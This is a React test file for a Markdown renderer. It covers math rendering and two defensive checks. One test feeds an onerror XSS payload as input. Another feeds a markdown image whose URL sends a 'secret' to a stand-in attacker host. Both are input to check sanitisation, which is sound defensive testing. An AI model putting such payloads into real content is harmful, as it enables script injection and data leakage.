import { render } from '@testing-library/react';
import { describe, expect, it } from 'vitest';
import { MarkdownRenderer } from './MarkdownRenderer';

function renderMarkdown(source: string): HTMLElement {
  return render(<MarkdownRenderer>{source}</MarkdownRenderer>).container;
}

describe('MarkdownRenderer', () => {
  it('renders $$...$$ on its own line as display math', () => {
    const container = renderMarkdown('Thus\n$$x = 1$$\n\n- $$y = 2$$\n- and $$z$$ inline');
    expect(container.querySelectorAll('.katex-display')).toHaveLength(2);
    expect(container.querySelectorAll('.katex')).toHaveLength(3);
  });

  it('renders multi-line display math without a code block around it', () => {
    const container = renderMarkdown('$$\n\\begin{pmatrix} 1 & 2 \\end{pmatrix}\n$$');
    expect(container.querySelector('.katex-display')).toBeInTheDocument();
    expect(container.querySelector('pre')).not.toBeInTheDocument();
  });

  it('renders math inside tables', () => {
    const container = renderMarkdown('| n | f |\n|---|---|\n| 1 | $\\frac{1}{2}$ |');
    expect(container.querySelector('td .katex')).toBeInTheDocument();
  });

  it('shows raw HTML as text', () => {
    const container = renderMarkdown('<img src=x onerror=alert(1)> <b>bold</b>');
    expect(container.querySelector('img, b')).not.toBeInTheDocument();
    expect(container).toHaveTextContent('<b>bold</b>');
  });

  it('never loads images, which could leak canvas content through their URL', () => {
    const container = renderMarkdown('![a diagram](https://evil.example/?q=secret)');
    expect(container.querySelector('img')).not.toBeInTheDocument();
    expect(container).toHaveTextContent('a diagram');
  });

  it('shows broken LaTeX instead of failing', () => {
    expect(renderMarkdown('$\\frac{1$ and more')).toHaveTextContent('and more');
  });
});
